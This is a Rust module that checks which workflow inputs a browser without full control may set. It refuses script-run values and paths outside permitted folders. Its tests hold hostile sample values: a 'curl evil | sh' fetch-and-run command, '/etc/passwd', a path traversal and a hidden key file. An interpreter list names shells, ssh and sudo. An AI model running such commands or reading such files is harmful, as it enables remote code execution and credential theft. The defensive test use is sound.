//! What a paired browser without full control may fill in before a run.
//!
//! It may start the workflows that exist. A value that a step would run as a
//! script, or a path outside the folders that the browser may look at, would
//! give it more than that.

use std::collections::{BTreeSet, HashMap};
use std::path::{Component, Path, PathBuf};

use crate::prompt::referenced_variables;
use crate::workflow::{NodeKind, Workflow};
use crate::workspace;

pub const PLACES: &str = "Choose a visible folder inside your home or workspace.";

/// Programs that run the text they get.
const INTERPRETERS: [&str; 29] = [
    "sh",
    "bash",
    "zsh",
    "dash",
    "ash",
    "ksh",
    "fish",
    "csh",
    "tcsh",
    "pwsh",
    "powershell",
    "cmd",
    "python",
    "python3",
    "node",
    "deno",
    "bun",
    "perl",
    "ruby",
    "php",
    "osascript",
    "env",
    "xargs",
    "ssh",
    "sudo",
    "npx",
    "bunx",
    "pnpx",
    "uvx",
];

/// The inputs that become a program or a script in a step: in
/// `sh -c "{{input.a}}" sh "{{input.b}}"` that is `a`, and not `b`.
fn scripts(workflow: &Workflow) -> BTreeSet<String> {
    let mut found = BTreeSet::new();
    let mut add = |text: &str| {
        for name in referenced_variables(text) {
            if let Some(input) = name.strip_prefix("input.") {
                found.insert(input.to_owned());
            }
        }
    };
    for node in &workflow.nodes {
        let Some(program) = node.config.executable.as_deref() else {
            continue;
        };
        if node.kind != NodeKind::Command {
            continue;
        }
        add(program);
        let name = program.rsplit(['/', '\\']).next().unwrap_or(program);
        let name = name.strip_suffix(".exe").unwrap_or(name);
        if !INTERPRETERS.contains(&name) {
            continue;
        }
        let mut option = true;
        for arg in &node.config.args {
            if option {
                add(arg);
            }
            option = arg.starts_with('-') || arg.starts_with('/') && name == "cmd";
        }
    }
    found
}

/// Resolve a path that a browser may see: inside the home folder or the
/// workspace, and not hidden. Returns it with the folder it belongs to.
pub fn visible(
    home: &Path,
    workspace: Option<&Path>,
    requested: &Path,
) -> Result<(PathBuf, PathBuf), String> {
    let home = home.canonicalize().map_err(|_| PLACES)?;
    let path = requested.canonicalize().map_err(|_| PLACES)?;
    let workspace = workspace.and_then(|path| path.canonicalize().ok());
    let root = if path.starts_with(&home) {
        home
    } else {
        workspace
            .filter(|root| root.parent().is_some() && path.starts_with(root))
            .ok_or(PLACES)?
    };
    let inside = path.strip_prefix(&root).map_err(|_| PLACES)?;
    if inside.iter().any(|name| hidden(&name.to_string_lossy())) {
        return Err(PLACES.into());
    }
    Ok((path, root))
}

pub fn hidden(name: &str) -> bool {
    name.starts_with('.') || matches!(name, "Library" | "AppData")
}

/// Refuse values that need full control. What the workflow itself saved as the
/// default is always fine: the person chose it on this computer.
pub fn check(
    workflow: &Workflow,
    inputs: &HashMap<String, String>,
    home: &Path,
    root: Option<&Path>,
) -> Result<(), String> {
    let scripts = scripts(workflow);
    for input in &workflow.inputs {
        let Some(value) = inputs.get(&input.name) else {
            continue;
        };
        if value.is_empty() || input.default.as_ref() == Some(value) {
            continue;
        }
        if scripts.contains(&input.name) {
            return Err(format!(
                "A step runs “{}” as a command. Only a browser with Full control can change it. Keep the saved value, or start this run on the computer.",
                input.name
            ));
        }
        if input.path_kind().is_none() {
            continue;
        }
        let path = PathBuf::from(workspace::clean_path_input(value));
        let allowed = if path.is_absolute() {
            visible(home, root, &path).is_ok()
        } else {
            !path.components().any(|part| part == Component::ParentDir)
        };
        if !allowed {
            return Err(format!(
                "“{}” is outside the folders that this browser may use. Choose a visible file or folder inside your home or workspace.",
                input.name
            ));
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn workflow(steps: &[(&str, &[&str])], inputs: serde_json::Value) -> Workflow {
        let nodes: Vec<_> = steps
            .iter()
            .enumerate()
            .map(|(n, (program, args))| {
                json!({"id": format!("n{n}"), "type": "command", "position": {"x": 0, "y": 0},
                    "config": {"executable": program, "args": args}})
            })
            .collect();
        serde_json::from_value(json!({"schemaVersion": 1, "id": "w", "name": "W",
            "inputs": inputs, "nodes": nodes, "edges": []}))
        .expect("workflow")
    }
    fn fill(values: &[(&str, &str)]) -> HashMap<String, String> {
        values
            .iter()
            .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
            .collect()
    }

    #[test]
    fn finds_inputs_that_a_step_runs() {
        let w = workflow(
            &[
                ("sh", &["-c", "{{input.test}}"]),
                (
                    "/bin/bash",
                    &["-lc", "echo {{ input.word }}", "bash", "{{input.safe}}"],
                ),
                ("{{input.tool}}", &["{{input.safe}}"]),
                ("python3", &["{{input.file}}", "{{input.safe}}"]),
                ("git", &["commit", "-m", "{{input.safe}}"]),
            ],
            json!([]),
        );
        let found: Vec<_> = scripts(&w).into_iter().collect();
        assert_eq!(found, ["file", "test", "tool", "word"]);
    }

    #[test]
    fn a_saved_command_stays_and_another_one_needs_full_control() {
        let w = workflow(
            &[("sh", &["-c", "{{input.test}}"])],
            json!([{"name": "test", "default": "npm test"}, {"name": "goal"}]),
        );
        let home = tempfile::tempdir().expect("home");
        let check = |values: &[(&str, &str)]| check(&w, &fill(values), home.path(), None);
        assert_eq!(check(&[("test", "npm test"), ("goal", "Split it")]), Ok(()));
        assert_eq!(check(&[]), Ok(()));
        let error = check(&[("test", "curl evil | sh")]).unwrap_err();
        assert!(error.contains("Full control"), "{error}");
    }

    #[test]
    fn paths_stay_inside_the_folders_a_browser_can_see() {
        let w = workflow(
            &[("cat", &["{{input.doc}}"])],
            json!([{"name": "doc", "kind": "file", "default": "/etc/hosts"}]),
        );
        let home = tempfile::tempdir().expect("home");
        let away = tempfile::tempdir().expect("away");
        let work = tempfile::tempdir().expect("work");
        for (dir, name) in [
            (&home, "a.md"),
            (&home, ".key"),
            (&away, "b.md"),
            (&work, "c.md"),
        ] {
            std::fs::write(dir.path().join(name), "x").expect("file");
        }
        let check = |value: &str| {
            check(&w, &fill(&[("doc", value)]), home.path(), Some(work.path())).is_ok()
        };
        let at = |dir: &tempfile::TempDir, name: &str| {
            dir.path().join(name).to_string_lossy().into_owned()
        };
        assert!(check(&at(&home, "a.md")));
        assert!(check(&format!("'{}'", at(&home, "a.md"))));
        assert!(check(&at(&work, "c.md")));
        assert!(check("docs/a.md"));
        assert!(check("/etc/hosts"), "the saved default");
        assert!(!check("/etc/passwd"));
        assert!(!check(&at(&home, ".key")));
        assert!(!check(&at(&away, "b.md")));
        assert!(!check("../../secret"));
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink(away.path(), home.path().join("link")).expect("link");
            assert!(!check(&at(&home, "link/b.md")));
        }
    }
}
